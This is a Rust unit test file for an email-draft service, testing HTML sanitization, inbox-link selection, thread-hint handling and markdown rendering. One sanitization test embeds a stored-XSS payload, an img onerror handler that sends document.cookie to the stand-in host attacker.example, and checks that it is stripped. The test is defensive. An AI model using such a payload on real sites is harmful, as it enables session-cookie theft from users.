use super::*;
use base64::engine::general_purpose::URL_SAFE_NO_PAD;

fn input_with_body_html(html: &str) -> CreateDraftInput {
    CreateDraftInput {
        frozen_signature_html: None,
        draft_generation: 0,
        sender_email: None,
        db_id: None,
        provider_id: None,
        replying_to_id: None,
        provider_thread_id: None,
        thread_db_id: None,
        subject: String::new(),
        to: vec![],
        cc: vec![],
        bcc: vec![],
        body_text: None,
        body_html: Some(URL_SAFE_NO_PAD.encode(html)),
        body_macro: None,
        body_markdown: None,
        headers_json: None,
        send_time: None,
        include_signature: None,
        actor: None,
        draft_client_binding: None,
        thread_client_binding: None,
    }
}

#[test]
fn sanitizes_the_decoded_body() {
    // Stored XSS: this body is rendered via innerHTML by every user the thread
    // is shared with, so the handler must not survive the round trip.
    let mut input = input_with_body_html(
        r#"<body><p>hello</p><img src=x onerror="fetch('https://attacker.example/?c='+document.cookie)"></body>"#,
    );

    decode_and_sanitize_html_body(&mut input).expect("decodes");

    let body = input.body_html.expect("body kept");
    assert!(body.contains("<p>hello</p>"), "got: {body}");
    assert!(
        !body.to_ascii_lowercase().contains("onerror"),
        "got: {body}"
    );
    assert!(!body.contains("attacker.example"), "got: {body}");
}

#[test]
fn keeps_signature_marker_so_injection_stays_idempotent() {
    // Sanitization runs before maybe_inject_signature; if the marker class were
    // stripped, has_signature would miss a client-baked signature and we would
    // append a second one.
    let mut input =
        input_with_body_html(r#"<p>hi</p><div class="macro-email-signature"><p>Regards</p></div>"#);

    decode_and_sanitize_html_body(&mut input).expect("decodes");

    let body = input.body_html.expect("body kept");
    assert!(super::super::signature::has_signature(&body), "got: {body}");
}

#[test]
fn missing_body_html_is_left_alone() {
    let mut input = input_with_body_html("<p>x</p>");
    input.body_html = None;

    decode_and_sanitize_html_body(&mut input).expect("decodes");

    assert!(input.body_html.is_none());
}

fn test_link(id: Uuid, owner: &str, email: &str, is_primary: bool) -> Link {
    use crate::domain::models::UserProvider;
    Link {
        id,
        macro_id: macro_user_id::user_id::MacroUserIdStr::try_from_email(owner).unwrap(),
        fusionauth_user_id: "fa-user".to_string(),
        email_address: macro_user_id::email::EmailStr::try_from(email.to_string()).unwrap(),
        provider: UserProvider::Gmail,
        is_sync_active: true,
        is_primary,
        created_at: chrono::Utc::now(),
        updated_at: chrono::Utc::now(),
    }
}

fn caller() -> macro_user_id::user_id::MacroUserIdStr<'static> {
    macro_user_id::user_id::MacroUserIdStr::try_from_email("user@test.com").unwrap()
}

#[test]
fn explicit_link_id_selects_accessible_link() {
    let id1 = Uuid::from_u128(1);
    let id2 = Uuid::from_u128(2);
    let links = vec![
        test_link(id1, "user@test.com", "user@test.com", true),
        test_link(id2, "user@test.com", "other@test.com", false),
    ];
    let resolved = resolve_target_link(&links, Some(id2), &caller()).unwrap();
    assert_eq!(resolved.id, id2);
}

#[test]
fn explicit_link_id_outside_accessible_set_is_rejected() {
    let links = vec![test_link(
        Uuid::from_u128(1),
        "user@test.com",
        "user@test.com",
        true,
    )];
    let result = resolve_target_link(&links, Some(Uuid::from_u128(99)), &caller());
    assert!(matches!(result, Err(EmailErr::InboxNotFound)));
}

#[test]
fn no_link_id_falls_back_to_callers_primary() {
    let primary = Uuid::from_u128(1);
    let links = vec![
        test_link(
            Uuid::from_u128(2),
            "user@test.com",
            "secondary@test.com",
            false,
        ),
        test_link(primary, "user@test.com", "user@test.com", true),
    ];
    let resolved = resolve_target_link(&links, None, &caller()).unwrap();
    assert_eq!(resolved.id, primary);
}

#[test]
fn delegated_primary_is_never_the_callers_default() {
    // A delegated inbox is primary for its own account; without the macro_id
    // guard it would be picked as the caller's default target.
    let own_primary = Uuid::from_u128(1);
    let links = vec![
        test_link(
            Uuid::from_u128(2),
            "delegator@test.com",
            "delegator@test.com",
            true,
        ),
        test_link(own_primary, "user@test.com", "user@test.com", true),
    ];
    let resolved = resolve_target_link(&links, None, &caller()).unwrap();
    assert_eq!(resolved.id, own_primary);
}

#[test]
fn no_link_id_and_no_primary_is_rejected() {
    let result = resolve_target_link(&[], None, &caller());
    assert!(matches!(result, Err(EmailErr::InboxNotFound)));
}

fn thread_row(link_id: Uuid, provider_id: Option<&str>) -> ThreadRow {
    let now = chrono::Utc::now();
    ThreadRow {
        db_id: Uuid::from_u128(0xbeef),
        provider_id: provider_id.map(str::to_owned),
        link_id,
        inbox_visible: true,
        is_read: true,
        has_received_mail: true,
        latest_inbound_message_ts: None,
        latest_outbound_message_ts: None,
        latest_non_spam_message_ts: None,
        created_at: now,
        updated_at: now,
        project_id: None,
    }
}

#[test]
fn thread_hint_attaches_to_an_owned_thread_and_adopts_its_provider_id() {
    let link_id = Uuid::from_u128(1);
    let thread = thread_row(link_id, Some("provider-7"));
    match resolve_thread_hint(Some(&thread), link_id) {
        ThreadHintOutcome::Attach { provider_thread_id } => {
            assert_eq!(provider_thread_id.as_deref(), Some("provider-7"));
        }
        ThreadHintOutcome::CreateNew => panic!("expected attach"),
    }
}

// A hint naming another inbox's thread and one naming no thread at all must
// behave identically — the hint is untrusted input and must not act as a
// thread-existence oracle. Neither becomes the new thread's primary key.
#[test]
fn foreign_and_unknown_thread_hints_both_create_a_fresh_thread() {
    let foreign = thread_row(Uuid::from_u128(2), None);
    assert!(matches!(
        resolve_thread_hint(Some(&foreign), Uuid::from_u128(1)),
        ThreadHintOutcome::CreateNew
    ));
    assert!(matches!(
        resolve_thread_hint(None, Uuid::from_u128(1)),
        ThreadHintOutcome::CreateNew
    ));
}

mod markdown_body {
    use super::*;
    use crate::domain::markdown_body::{
        MarkdownBodyRenderer, RenderMarkdownFuture, RenderedMarkdownBody,
        UnavailableMarkdownBodyRenderer,
    };

    const MARKDOWN: &str = "1. **First** step\n2. Second step\n";
    const HTML: &str =
        "<ol><li value=\"1\"><strong>First</strong> step</li><li value=\"2\">Second step</li></ol>";
    const TEXT: &str = "First step\n\nSecond step";

    struct Renderer;
    impl MarkdownBodyRenderer for Renderer {
        fn render<'a>(&'a self, markdown: &'a str) -> RenderMarkdownFuture<'a> {
            Box::pin(async move {
                assert_eq!(markdown, MARKDOWN);
                Ok(RenderedMarkdownBody {
                    html: HTML.to_owned(),
                    text: TEXT.to_owned(),
                })
            })
        }
    }

    fn input_with_markdown() -> CreateDraftInput {
        let mut input = input_with_body_html("");
        input.body_html = None;
        input.body_markdown = Some(MARKDOWN.to_owned());
        input
    }

    #[tokio::test]
    async fn replaces_the_markdown_with_its_rendered_html_and_text() {
        let mut input = input_with_markdown();

        render_markdown_body(&Renderer, &mut input)
            .await
            .expect("renders");

        assert_eq!(input.body_markdown, None);
        assert_eq!(input.body_html, Some(URL_SAFE_NO_PAD.encode(HTML)));
        assert_eq!(input.body_text.as_deref(), Some(TEXT));
    }

    #[tokio::test]
    async fn refuses_markdown_alongside_another_body() {
        for other in ["text", "html", "macro"] {
            let mut input = input_with_markdown();
            match other {
                "text" => input.body_text = Some("raw".to_owned()),
                "html" => input.body_html = Some(URL_SAFE_NO_PAD.encode("<p>raw</p>")),
                _ => input.body_macro = Some("raw".to_owned()),
            }

            let result = render_markdown_body(&Renderer, &mut input).await;

            assert!(
                matches!(result, Err(EmailErr::InvalidDraft(_))),
                "{other}: {result:?}"
            );
        }
    }

    #[tokio::test]
    async fn a_body_without_markdown_is_left_alone() {
        let mut input = input_with_body_html("<p>x</p>");

        render_markdown_body(&UnavailableMarkdownBodyRenderer, &mut input)
            .await
            .expect("nothing to render");

        assert_eq!(input.body_html, Some(URL_SAFE_NO_PAD.encode("<p>x</p>")));
        assert_eq!(input.body_text, None);
    }

    #[tokio::test]
    async fn a_host_without_a_renderer_refuses_markdown() {
        let mut input = input_with_markdown();

        let result = render_markdown_body(&UnavailableMarkdownBodyRenderer, &mut input).await;

        assert!(matches!(result, Err(EmailErr::MarkdownBodyUnavailable)));
    }
}
